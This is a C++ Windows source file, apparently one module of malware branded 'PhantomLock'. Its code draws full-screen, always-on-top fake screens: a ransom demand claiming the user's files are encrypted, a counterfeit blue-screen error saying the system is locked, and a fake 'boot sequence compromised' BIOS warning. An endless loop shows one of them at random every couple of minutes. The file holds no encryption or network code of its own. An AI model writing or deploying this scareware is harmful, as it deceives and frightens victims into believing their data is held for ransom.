#include "fake_screens.h"
#include <windows.h>
#include <thread>
#include <chrono>

void ShowRansomNote() {
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"STATIC", L"",
                                WS_POPUP | WS_VISIBLE, 0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
                                nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    HDC hdc = GetDC(hwnd);
    HBRUSH brush = CreateSolidBrush(RGB(10, 10, 10));
    RECT rect = {0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN)};
    FillRect(hdc, &rect, brush);
    DeleteObject(brush);
    SetTextColor(hdc, RGB(255, 0, 0));
    SetBkMode(hdc, TRANSPARENT);
    HFONT font = CreateFontW(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                              DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                              CLEARTYPE_QUALITY, VARIABLE_PITCH, L"Impact");
    SelectObject(hdc, font);
    DrawTextW(hdc, L"PHANTOMLOCK\n\nYOUR FILES ARE ENCRYPTED\nPAY THE RANSOM OR LOSE ACCESS", -1, &rect,
              DT_CENTER | DT_VCENTER | DT_WORDBREAK);
    DeleteObject(font);
    ReleaseDC(hwnd, hdc);
    Sleep(7000);
    DestroyWindow(hwnd);
}

void ShowFakeBSOD() {
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"STATIC", L"",
                                WS_POPUP | WS_VISIBLE, 0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
                                nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    HDC hdc = GetDC(hwnd);
    HBRUSH brush = CreateSolidBrush(RGB(0, 0, 170));
    RECT rect = {0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN)};
    FillRect(hdc, &rect, brush);
    DeleteObject(brush);
    SetTextColor(hdc, RGB(255, 255, 255));
    SetBkMode(hdc, TRANSPARENT);
    HFONT font = CreateFontW(32, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                              DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                              CLEARTYPE_QUALITY, VARIABLE_PITCH, L"Segoe UI");
    SelectObject(hdc, font);
    DrawTextW(hdc, L"A fatal system error has occurred.\n\n*** STOP: 0xC000013A\n\nYour system is locked by PhantomLock.", -1, &rect,
              DT_CENTER | DT_VCENTER | DT_WORDBREAK);
    DeleteObject(font);
    ReleaseDC(hwnd, hdc);
    Sleep(6000);
    DestroyWindow(hwnd);
}

void ShowFakeBIOS() {
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"STATIC", L"",
                                WS_POPUP | WS_VISIBLE, 0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
                                nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    HDC hdc = GetDC(hwnd);
    HBRUSH brush = CreateSolidBrush(RGB(0, 0, 0));
    RECT rect = {0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN)};
    FillRect(hdc, &rect, brush);
    DeleteObject(brush);
    SetTextColor(hdc, RGB(0, 255, 0));
    SetBkMode(hdc, TRANSPARENT);
    HFONT font = CreateFontW(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
                              DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                              CLEARTYPE_QUALITY, VARIABLE_PITCH, L"Consolas");
    SelectObject(hdc, font);
    DrawTextW(hdc, L"Phoenix SecureBoot 7.1\n\n[WARNING] BOOT SEQUENCE COMPROMISED\nPress F1 to continue...", -1, &rect,
              DT_LEFT | DT_TOP | DT_WORDBREAK);
    DeleteObject(font);
    ReleaseDC(hwnd, hdc);
    Sleep(5000);
    DestroyWindow(hwnd);
}

void StartFakeScreens() {
    while (true) {
        Sleep((rand() % 90 + 90) * 1000);
        int choice = rand() % 3;
        if (choice == 0) ShowRansomNote();
        else if (choice == 1) ShowFakeBSOD();
        else ShowFakeBIOS();
    }
}
